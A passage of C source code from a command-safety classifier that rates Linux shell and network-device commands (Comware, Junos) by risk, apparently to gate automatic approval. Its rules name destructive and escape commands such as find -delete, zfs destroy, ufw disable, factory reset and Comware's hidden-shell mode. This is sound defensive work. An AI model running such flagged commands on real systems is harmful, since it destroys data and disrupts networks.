                        if (w[i + 1]) wlv = sed_script_level(w + i + 1);
                        else expect_script = 1;
                        break;
                    }
                    if (c == 'f') {
                        wlv = CMD_UNKNOWN;
                        script_seen = 1;
                        if (!w[i + 1]) expect_value = 1;
                        break;
                    }
                    if (c == 'l') {
                        if (!w[i + 1]) expect_value = 1;
                        break;
                    }
                    if (c == 'n' || c == 'E' || c == 'r' || c == 's' ||
                        c == 'z' || c == 'u')
                        continue;
                    wlv = CMD_UNKNOWN;
                    break;
                }
            } else if (!script_seen) {
                wlv = sed_script_level(w);
                script_seen = 1;
            }
            if (wlv > level) level = wlv;
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size,
                     level == CMD_WRITE ? "sed: in-place edit or w/W script command"
                                        : "sed: -f/unrecognised flag or an e script command");
        return level > redir ? level : redir;
    }

    if (tok_eq(base1, base1_len, "perl")) {
        /* Not a read command in any form -- at least UNKNOWN, WRITE if
         * "-i" (in-place edit, any spelling incl. combined "-pie", "-0pi")
         * appears anywhere in a short flag cluster. */
        CmdSafetyLevel level = CMD_UNKNOWN;
        const char *scan = p;
        const char *ts;
        size_t tl;
        while (next_token(&scan, &ts, &tl)) {
            if (tl > 1 && ts[0] == '-' && ts[1] != '-') {
                for (size_t i = 1; i < tl; i++) {
                    if (ts[i] == 'i') { level = CMD_WRITE; break; }
                }
            }
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size,
                     level == CMD_WRITE ? "perl in-place edit" : "perl: not a read command");
        return level > redir ? level : redir;
    }

    if (tok_eq(base1, base1_len, "nft")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq(tok2_start, tok2_len, "flush")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "nft flush");
                return CMD_CRITICAL;
            }
        }
    }

    if (tok_eq(base1, base1_len, "ufw")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq(tok2_start, tok2_len, "reset")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "ufw reset");
                return CMD_CRITICAL;
            }
            if (tok_eq(tok2_start, tok2_len, "disable")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "ufw disable");
                return CMD_CRITICAL;
            }
            /* ufw status: a pure query, not a config change (F8, spec 3.3
             * / 17 corner case) -- narrow SAFE override, doesn't touch any
             * other ufw form */
            if (tok_eq(tok2_start, tok2_len, "status"))
                return CMD_READ;
        }
        return CMD_WRITE;
    }

    if (tok_eq(base1, base1_len, "zpool") || tok_eq(base1, base1_len, "zfs")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq(tok2_start, tok2_len, "destroy") ||
                (tok_eq(base1, base1_len, "zfs") && tok_eq(tok2_start, tok2_len, "rollback"))) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "%.*s %.*s",
                             (int)base1_len, base1, (int)tok2_len, tok2_start);
                return CMD_CRITICAL;
            }
        }
    }

    /* service / init-system stop forms with a middle wildcard target
     * ("service <x> stop", "rc-service <x> stop", "/etc/init.d/<x> stop") --
     * these don't fit the cmd+subcmd table shape because the target name
     * sits between the command and the verb (spec 3.1 F6). */
    if (tok_eq(base1, base1_len, "service") || tok_eq(base1, base1_len, "rc-service")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            const char *p3 = p2;
            if (next_token(&p3, &tok3_start, &tok3_len) &&
                tok_eq(tok3_start, tok3_len, "stop")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "%.*s stop: stops a running service",
                             (int)base1_len, base1);
                return CMD_CRITICAL;
            }
        }
        CmdSafetyLevel level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "%.*s command", (int)base1_len, base1);
        return level > redir ? level : redir;
    }
    if (tok_prefix(tok1_start, tok1_len, "/etc/init.d/")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq(tok2_start, tok2_len, "stop")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "init.d stop: stops a running service");
            return CMD_CRITICAL;
        }
        CmdSafetyLevel level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "init.d service command");
        return level > redir ? level : redir;
    }

    /* ifconfig <if> down: verb is the last token, target is the middle one */
    if (tok_eq(base1, base1_len, "ifconfig")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        while (next_token(&scan, &ts, &tl)) {
            if (tok_eq(ts, tl, "down")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "ifconfig down: drops the interface");
                return CMD_CRITICAL;
            }
        }
        return redir;
    }

    /* find: -delete, -exec/-execdir/-ok/-okdir, -fprint, -fprint0,
     * -fprintf, -fls, and any
     * primary outside the known-safe set. Read word by word with shell
     * quoting so an -exec's "\;" or ';' terminator ends only that -exec
     * and the scan carries on to the primaries after it (F9). */
    if (tok_eq(base1, base1_len, "find")) {
        const char *scan = p;
        char w[512];
        int trunc = 0;
        const char *rs, *re;
        CmdSafetyLevel level = CMD_READ;
        while (next_shell_word(&scan, seg_end, w, sizeof w, &trunc, &rs, &re)) {
            size_t wl = strlen(w);
            if (tok_has_active_expansion(rs, (size_t)(re - rs))) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            }
            if (wl == 0 || w[0] != '-') continue; /* path, operand, ( ) ! */

            if (tok_eq(w, wl, "-delete")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "find -delete: removes matched files");
                return CMD_CRITICAL;
            }

            if (tok_eq(w, wl, "-exec") || tok_eq(w, wl, "-execdir")
                || tok_eq(w, wl, "-ok") || tok_eq(w, wl, "-okdir")) {
                const char *cmd_start = NULL, *cmd_end = NULL;
                char first[512];
                char cw[512];
                const char *crs, *cre;
                int ctrunc = 0;
                first[0] = '\0';
                while (next_shell_word(&scan, seg_end, cw, sizeof cw, &ctrunc, &crs, &cre)) {
                    if (strcmp(cw, ";") == 0 || strcmp(cw, "+") == 0) break;
                    if (!cmd_start) {
                        cmd_start = crs;
                        snprintf(first, sizeof first, "%s", cw);
                    }
                    cmd_end = cre;
                }
                if (!cmd_start || !cmd_end) {
                    if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                    continue;
                }
                {
                    const char *ebase;
                    size_t ebase_len;
                    ebase = strip_path(first, strlen(first), &ebase_len);
                    if (tok_eq(ebase, ebase_len, "rm") || tok_eq(ebase, ebase_len, "shred")
                        || tok_eq(ebase, ebase_len, "unlink")) {
                        if (reason_buf && reason_buf_size > 0)
                            snprintf(reason_buf, reason_buf_size,
                                     "find %s: removes matched files", w);
                        return CMD_CRITICAL;
                    }
                }
                {
                    CmdSafetyLevel sub = classify_linux_segment(cmd_start,
                                             (size_t)(cmd_end - cmd_start), NULL, 0);
                    if (sub < CMD_UNKNOWN) sub = CMD_UNKNOWN;
                    if (sub > level) level = sub;
                }
                continue;
            }

            if (tok_eq(w, wl, "-fprint") || tok_eq(w, wl, "-fprint0") ||
                tok_eq(w, wl, "-fls") || tok_eq(w, wl, "-fprintf")) {
                if (level < CMD_WRITE) level = CMD_WRITE;
                continue;
            }

            {
                int takes_value = 0;
                if (find_primary_is_allowed(w, wl, &takes_value)) {
                    if (takes_value) {
                        char v[512];
                        const char *vs, *ve;
                        int vtrunc = 0;
                        (void)next_shell_word(&scan, seg_end, v, sizeof v, &vtrunc, &vs, &ve);
                    }
                    continue;
                }
            }
            if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size,
                     "find: primary outside the known-safe set, or -exec/-fprint*");
        return level > redir ? level : redir;
    }

    /* sort: -o/--output (and any abbreviation of it) writes a file;
     * --compress-program and every other unlisted flag are UNKNOWN. */
    if (tok_eq(base1, base1_len, "sort")) {
        CmdSafetyLevel level = flag_scan(&sort_spec, p, NULL);
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size,
                     level == CMD_WRITE ? "sort -o/--output: writes to a file"
                                        : "sort: flag outside the known-safe set");
        return level > redir ? level : redir;
    }

    /* uniq: a second operand is the output file. */
    if (tok_eq(base1, base1_len, "uniq")) {
        int operands = 0;
        CmdSafetyLevel level = flag_scan(&uniq_spec, p, &operands);
        if (operands >= 2) level = CMD_WRITE;
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size,
                     level == CMD_WRITE ? "uniq: a second file argument is the output file"
                                        : "uniq: flag outside the known-safe set");
        return level > redir ? level : redir;
    }

    /* history: bare or "history N" lists. -p only expands (UNKNOWN); every
     * other option (-c -w -d -a -r -n -s, however combined) changes the
     * history list or file. */
    if (tok_eq(base1, base1_len, "history")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        CmdSafetyLevel level = CMD_READ;
        while (next_token(&scan, &ts, &tl)) {
            if (tok_is_obscured_flag(ts, tl)) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            } else if (tok_eq(ts, tl, "-p")) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            } else if (ts[0] == '-') {
                level = CMD_WRITE;
            } else {
                size_t k = 0;
                while (k < tl && isdigit((unsigned char)ts[k])) k++;
                if (k != tl && level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            }
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size, "history: modifies the history list or file");
        return level > redir ? level : redir;
    }

    /* Review row f: less (and man, whose pager is less) can spawn a shell
     * from inside the pager ("!cmd" typed in it), so READ is not a promise
     * that the process stays read-only. Left READ on purpose; the rules here
     * only check what the command line itself asks for (spec decision 11
     * records the row). */
    /* less: flags from less_spec (-o/-O/--log-file write a log file); a
     * "+cmd" operand is a command run on start, READ only for a line
     * number, G, g, F, or a /pattern or ?pattern search -- anything else
     * ("+!cmd" runs a shell, "+|" pipes, "+v" starts an editor, "+s" saves)
     * is UNKNOWN. */
    if (tok_eq(base1, base1_len, "less")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        CmdSafetyLevel level = CMD_READ;
        int only = 0;
        while (next_token(&scan, &ts, &tl)) {
            if (!flag_word(&less_spec, ts, tl, &scan, &level, &only)) continue;
            char w[512];
            tok_unquote(ts, tl, w, sizeof w);
            if (w[0] != '+') continue;
            const char *c = w + 1;
            if (*c == '+') c++;
            int ok;
            if (*c == '/' || *c == '?') ok = 1;
            else {
                while (isdigit((unsigned char)*c)) c++;
                if (*c && strchr("gGpF%", *c)) c++;
                ok = (*c == '\0');
            }
            if (!ok && level < CMD_UNKNOWN) level = CMD_UNKNOWN;
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size,
                     level == CMD_WRITE ? "less: log-file flag writes to a file"
                                        : "less: start-up command or flag outside the known-safe set");
        return level > redir ? level : redir;
    }

    /* date: "+FORMAT" and the display options are READ; any other operand
     * sets the clock (as does -s/--set, also caught above). */
    if (tok_eq(base1, base1_len, "date")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        CmdSafetyLevel level = CMD_READ;
        int only = 0;
        while (next_token(&scan, &ts, &tl)) {
            if (!flag_word(&date_spec, ts, tl, &scan, &level, &only)) continue;
            char w[8];
            tok_unquote(ts, tl, w, sizeof w);
            if (w[0] != '+') level = CMD_WRITE;
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size, "date: sets the clock or uses an unlisted flag");
        return level > redir ? level : redir;
    }

    /* The other READ commands with a flag allow-list (read_cmd_specs). */
    for (int i = 0; read_cmd_specs[i].cmd; i++) {
        if (!tok_eq(base1, base1_len, read_cmd_specs[i].cmd)) continue;
        int operands = 0;
        CmdSafetyLevel level = flag_scan(read_cmd_specs[i].spec, p, &operands);
        if (read_cmd_specs[i].operands && operands > 0) level = CMD_WRITE;
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size,
                     level == CMD_WRITE ? "%s: flag or argument that writes or changes state"
                                        : "%s: flag outside the known-safe set",
                     read_cmd_specs[i].cmd);
        return level > redir ? level : redir;
    }

    /* mount: bare (queries current mounts) is SAFE, mount with arguments
     * changes system state (WRITE). */
    if (tok_eq(base1, base1_len, "mount")) {
        const char *p2 = p;
        if (!next_token(&p2, &tok2_start, &tok2_len))
            return redir;
        CmdSafetyLevel level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "mount: mounts a filesystem");
        return level > redir ? level : redir;
    }

    /* timedatectl set-*: prefix match on the subcommand */
    if (tok_eq(base1, base1_len, "timedatectl")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_prefix(tok2_start, tok2_len, "set-")) {
            CmdSafetyLevel level = CMD_WRITE;
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "timedatectl set-*: changes system clock config");
            return level > redir ? level : redir;
        }
        return redir;
    }

    if (has_sudo) {
        CmdSafetyLevel level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "sudo escalation of %.*s",
                     (int)base1_len, base1);
        return level > redir ? level : redir;
    }

    /* C2 fix (spec 3, coverage spec 3.3): no write/critical rule and no
     * sudo escalation claimed this command. This used to fall through to
     * SAFE here -- the audit C2 bug, where an unrecognised command
     * auto-approved at the lowest auto-approve level. It now reaches SAFE
     * only by matching the explicit allow-list above (the subcommand rules)
     * or linux_read_cmds below; anything else is honestly CMD_UNKNOWN,
     * combined with whatever scan_redirects already found -- a redirect
     * still raises UNKNOWN to WRITE ("frobnicate > /etc/passwd" is WRITE,
     * not UNKNOWN, because the redirect itself writes regardless of
     * whether "frobnicate" is recognised). */
    if (tok_in_list(base1, base1_len, linux_read_cmds))
        return redir;

    {
        CmdSafetyLevel level = CMD_UNKNOWN;
        if (reason_buf && reason_buf_size > 0) {
            if (base1_len == 0)
                snprintf(reason_buf, reason_buf_size,
                         "unrecognised command: the first word is empty after unquoting");
            else
                snprintf(reason_buf, reason_buf_size, "unrecognised command: %.*s",
                         (int)base1_len, base1);
        }
        return level > redir ? level : redir;
    }
}

/* ----- "conf t" on an unresolved platform -----
 * IOS accepts any unambiguous prefix of a keyword, and the shortest its
 * lookalikes cannot share here is "conf" ("con" is "connect"). The IOS table
 * says the same; this copy is for classify_unknown_segment(). tok_abbrev_ci()
 * is true when the token is a prefix of `word` at least `minlen` characters
 * long. */

static int tok_abbrev_ci(const char *tok, size_t tlen, const char *word, size_t minlen)
{
    return tlen >= minlen && tlen <= strlen(word) && ci_memcmp(tok, word, tlen) == 0;
}

/* "configure terminal" by any abbreviation: a prefix of "configure" of 4+
 * characters, then a prefix of "terminal". `rest` points just past the first
 * token. Enters configuration mode, so it is a WRITE. */
static int is_conf_terminal(const char *tok1, size_t len1, const char *rest)
{
    const char *t2;
    size_t l2;
    return tok_abbrev_ci(tok1, len1, "configure", 4) &&
           next_token(&rest, &t2, &l2) && tok_abbrev_ci(t2, l2, "terminal", 1);
}

/* ----- Rule-table platforms -----
 * Cisco IOS, NX-OS and ASA, Aruba AOS-CX, ArubaOS and AOS-S (ProCurve),
 * PAN-OS and FortiOS are rule tables (cmd_netrules_<vendor>.c), not code.
 * This splits the segment into words and hands them to the matcher. */

static CmdSafetyLevel classify_net_segment(const NetRuleset *rules, const char *seg,
                                           char *reason_buf, size_t reason_buf_size)
{
    NetWord fixed[32];
    NetWord *words = fixed;
    size_t cap = sizeof fixed / sizeof fixed[0];
    size_t n = 0;
    const char *p = seg;
    const char *end = seg + strlen(seg);
    NetWord w;
    const char *secret = NULL;
    CmdSafetyLevel level;

    while (next_token_to(&p, end, &w.s, &w.len)) {
        if (n == cap) {
            NetWord *more = xmalloc(2 * cap * sizeof *more);
            memcpy(more, words, n * sizeof *more);
            if (words != fixed) free(words);
            words = more;
            cap *= 2;
        }
        words[n++] = w;
    }
    level = netrules_classify(rules, words, n, reason_buf, reason_buf_size, &secret);
    if (words != fixed) free(words);
    if (secret) sens_note(secret);
    return level;
}

/* The configuration displays of the platforms without a table. No rule there
 * looks past its first words, so 32 are plenty. */
static __attribute__((noinline)) void sens_config_display(CmdPlatform platform, const char *seg)
{
    NetWord words[32];
    size_t n = 0;
    while (n < sizeof words / sizeof words[0] && next_token(&seg, &words[n].s, &words[n].len)) n++;
    if (cmd_secret_config_display(platform, words, n)) sens_note(SENS_STORE);
}

/* ----- Per-segment HPE Comware 5/7 (H3C) classification ----- */

static CmdSafetyLevel classify_hp_comware_segment(const char *seg, size_t seg_len,
                                                    char *reason_buf, size_t reason_buf_size)
{
    const char *p = seg;
    const char *tok1_start, *tok2_start, *tok3_start;
    size_t tok1_len, tok2_len, tok3_len;

    (void)seg_len;

    if (!next_token(&p, &tok1_start, &tok1_len))
        return CMD_READ;

    /* --- Safe commands: display, ping, tracert, ... --- */
    if (tok_prefix_ci(tok1_start, tok1_len, "display") ||
        tok_eq_ci(tok1_start, tok1_len, "ping") ||
        tok_eq_ci(tok1_start, tok1_len, "tracert") ||
        tok_eq_ci(tok1_start, tok1_len, "dir") ||
        tok_eq_ci(tok1_start, tok1_len, "more") ||
        tok_eq_ci(tok1_start, tok1_len, "quit") ||
        tok_eq_ci(tok1_start, tok1_len, "return") ||
        tok_eq_ci(tok1_start, tok1_len, "terminal") ||
        tok_eq_ci(tok1_start, tok1_len, "screen-length"))
        return CMD_READ;

    /* --- Critical: reboot / schedule reboot --- */
    if (tok_eq_ci(tok1_start, tok1_len, "reboot")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "reboot: device reboot");
        return CMD_CRITICAL;
    }
    if (tok_eq_ci(tok1_start, tok1_len, "schedule")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "reboot")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "schedule reboot: delayed device reboot");
            return CMD_CRITICAL;
        }
    }
    /* reset saved-configuration */
    if (tok_eq_ci(tok1_start, tok1_len, "reset")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "saved-configuration")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "reset saved-configuration: erases startup config");
                return CMD_CRITICAL;
            }
            /* reset bgp / ospf / ip routing-table / session -> critical
             * (adjacency / session reset) */
            if (tok_eq_ci(tok2_start, tok2_len, "bgp") ||
                tok_eq_ci(tok2_start, tok2_len, "ospf") ||
                tok_eq_ci(tok2_start, tok2_len, "session")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "reset %.*s: resets adjacency/session",
                             (int)tok2_len, tok2_start);
                return CMD_CRITICAL;
            }
            if (tok_eq_ci(tok2_start, tok2_len, "ip")) {
                const char *p3 = p2;
                if (next_token(&p3, &tok3_start, &tok3_len) &&
                    tok_prefix_ci(tok3_start, tok3_len, "routing-table")) {
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "reset ip routing-table");
                    return CMD_CRITICAL;
                }
            }
            /* reset counters / reset logbuffer -> write (spec WRITE list) */
            if (tok_eq_ci(tok2_start, tok2_len, "counters") ||
                tok_eq_ci(tok2_start, tok2_len, "logbuffer")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "reset %.*s",
                             (int)tok2_len, tok2_start);
                return CMD_WRITE;
            }
        }
    }
    /* restore factory-default */
    if (tok_eq_ci(tok1_start, tok1_len, "restore")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_prefix_ci(tok2_start, tok2_len, "factory")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "restore factory-default: full wipe");
            return CMD_CRITICAL;
        }
    }
    /* delete with /unreserved or a device-fs token; format */
    if (tok_eq_ci(tok1_start, tok1_len, "delete")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        while (next_token(&scan, &ts, &tl)) {
            if (tok_eq_ci(ts, tl, "/unreserved") || netrules_is_fs_word(ts, tl)) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "delete: permanent file delete");
                return CMD_CRITICAL;
            }
        }
    }
    if (tok_eq_ci(tok1_start, tok1_len, "format")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "format: filesystem format");
        return CMD_CRITICAL;
    }
    /* boot-loader file; startup saved-configuration */
    if (tok_eq_ci(tok1_start, tok1_len, "boot-loader")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "file")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "boot-loader file: next-boot image");
            return CMD_CRITICAL;
        }
    }
    if (tok_eq_ci(tok1_start, tok1_len, "startup")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "saved-configuration")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "startup saved-configuration: next-boot config");
            return CMD_CRITICAL;
        }
    }
    /* patch install; install activate/commit */
    if (tok_eq_ci(tok1_start, tok1_len, "patch")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "install")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "patch install: image install");
            return CMD_CRITICAL;
        }
    }
    if (tok_eq_ci(tok1_start, tok1_len, "install")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            (tok_eq_ci(tok2_start, tok2_len, "activate") ||
             tok_eq_ci(tok2_start, tok2_len, "commit"))) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "install %.*s: image install",
                         (int)tok2_len, tok2_start);
            return CMD_CRITICAL;
        }
    }
    /* irf member <n> renumber */
    if (tok_eq_ci(tok1_start, tok1_len, "irf")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "member")) {
            if (seg_has_token_ci(p2, (size_t)((seg + seg_len) - p2), "renumber")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "irf member renumber: reboots the member");
                return CMD_CRITICAL;
            }
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "irf-port: config command");
        return CMD_WRITE;
    }
    /* shutdown: interface down */
    if (tok_eq_ci(tok1_start, tok1_len, "shutdown")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "shutdown: interface down");
        return CMD_CRITICAL;
    }
    /* _cmdline-mode / xtd-cli-mode: escapes to the hidden shell */
    if (tok_eq_ci(tok1_start, tok1_len, "_cmdline-mode") ||
        tok_eq_ci(tok1_start, tok1_len, "xtd-cli-mode")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "%.*s: escapes to the hidden shell",
                     (int)tok1_len, tok1_start);
        return CMD_CRITICAL;
    }

    /* --- undo: negation prefix --- */
    if (tok_eq_ci(tok1_start, tok1_len, "undo")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "interface") ||
                tok_eq_ci(tok2_start, tok2_len, "vlan") ||
                tok_eq_ci(tok2_start, tok2_len, "local-user") ||
                tok_eq_ci(tok2_start, tok2_len, "ospf") ||
                tok_eq_ci(tok2_start, tok2_len, "bgp") ||
                tok_eq_ci(tok2_start, tok2_len, "irf") ||
                tok_eq_ci(tok2_start, tok2_len, "stp") ||
                tok_eq_ci(tok2_start, tok2_len, "acl") ||
                tok_eq_ci(tok2_start, tok2_len, "security-policy") ||
                tok_eq_ci(tok2_start, tok2_len, "nat")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "undo %.*s: removes config block",
                             (int)tok2_len, tok2_start);
                return CMD_CRITICAL;
            }
            if (tok_eq_ci(tok2_start, tok2_len, "ip")) {
                const char *p3 = p2;
                if (next_token(&p3, &tok3_start, &tok3_len) &&
                    tok_prefix_ci(tok3_start, tok3_len, "route-static")) {
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "undo ip route-static: removes static route");
                    return CMD_CRITICAL;
                }
            }
        }
        /* undo <anything not listed above> -> write */
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "undo (negation): modifies config");
        return CMD_WRITE;
    }

    /* --- Write commands --- */
    if (tok_eq_ci(tok1_start, tok1_len, "system-view") ||
        tok_eq_ci(tok1_start, tok1_len, "save") ||
        tok_eq_ci(tok1_start, tok1_len, "interface") ||
        tok_eq_ci(tok1_start, tok1_len, "vlan") ||
        tok_eq_ci(tok1_start, tok1_len, "ip") ||
        tok_eq_ci(tok1_start, tok1_len, "acl") ||
        tok_eq_ci(tok1_start, tok1_len, "ospf") ||
        tok_eq_ci(tok1_start, tok1_len, "bgp") ||
        tok_eq_ci(tok1_start, tok1_len, "stp") ||
        tok_eq_ci(tok1_start, tok1_len, "sysname") ||
        tok_eq_ci(tok1_start, tok1_len, "local-user") ||
        tok_eq_ci(tok1_start, tok1_len, "nat") ||
        tok_eq_ci(tok1_start, tok1_len, "security-zone") ||
        tok_eq_ci(tok1_start, tok1_len, "security-policy") ||
        tok_eq_ci(tok1_start, tok1_len, "radius") ||
        tok_eq_ci(tok1_start, tok1_len, "hwtacacs") ||
        tok_eq_ci(tok1_start, tok1_len, "snmp-agent") ||
        tok_eq_ci(tok1_start, tok1_len, "info-center") ||
        tok_eq_ci(tok1_start, tok1_len, "clock") ||
        tok_eq_ci(tok1_start, tok1_len, "ntp-service") ||
        tok_eq_ci(tok1_start, tok1_len, "irf-port") ||
        tok_eq_ci(tok1_start, tok1_len, "qos") ||
        tok_eq_ci(tok1_start, tok1_len, "port") ||
        tok_eq_ci(tok1_start, tok1_len, "lldp") ||
        tok_eq_ci(tok1_start, tok1_len, "poe") ||
        tok_eq_ci(tok1_start, tok1_len, "debugging")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "config command: %.*s",
                     (int)tok1_len, tok1_start);
        return CMD_WRITE;
    }

    /* No write/critical rule claimed this Comware line: honestly
     * CMD_UNKNOWN rather than a guessed CMD_WRITE (spec section 3). */
    if (reason_buf && reason_buf_size > 0)
        snprintf(reason_buf, reason_buf_size, "unrecognised Comware command: %.*s",
                 (int)tok1_len, tok1_start);
    return CMD_UNKNOWN;
}

/* ----- Per-segment Juniper Junos classification ----- */

static CmdSafetyLevel classify_junos_segment(const char *seg, size_t seg_len,
                                               char *reason_buf, size_t reason_buf_size)
{
    const char *p = seg;
    const char *tok1_start, *tok2_start, *tok3_start;
    size_t tok1_len, tok2_len, tok3_len;

    (void)seg_len;

    if (!next_token(&p, &tok1_start, &tok1_len))
        return CMD_READ;

    /* --- Safe commands --- */
    if (tok_prefix_ci(tok1_start, tok1_len, "show") ||
        tok_eq_ci(tok1_start, tok1_len, "ping") ||
        tok_eq_ci(tok1_start, tok1_len, "traceroute") ||
        tok_eq_ci(tok1_start, tok1_len, "help") ||
        tok_eq_ci(tok1_start, tok1_len, "exit") ||
        tok_eq_ci(tok1_start, tok1_len, "quit") ||
        tok_eq_ci(tok1_start, tok1_len, "top") ||
        tok_eq_ci(tok1_start, tok1_len, "up") ||
        tok_eq_ci(tok1_start, tok1_len, "compare"))
        return CMD_READ;

    /* run show / monitor traffic / monitor interface */
    if (tok_eq_ci(tok1_start, tok1_len, "run")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_prefix_ci(tok2_start, tok2_len, "show"))
            return CMD_READ;
    }
    if (tok_eq_ci(tok1_start, tok1_len, "monitor")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            (tok_eq_ci(tok2_start, tok2_len, "traffic") ||
             tok_eq_ci(tok2_start, tok2_len, "interface")))
            return CMD_READ;
    }
    /* file show / file list / file compare (safe); file copy / file
     * archive (write); file delete (critical) */
    if (tok_eq_ci(tok1_start, tok1_len, "file")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "show") ||
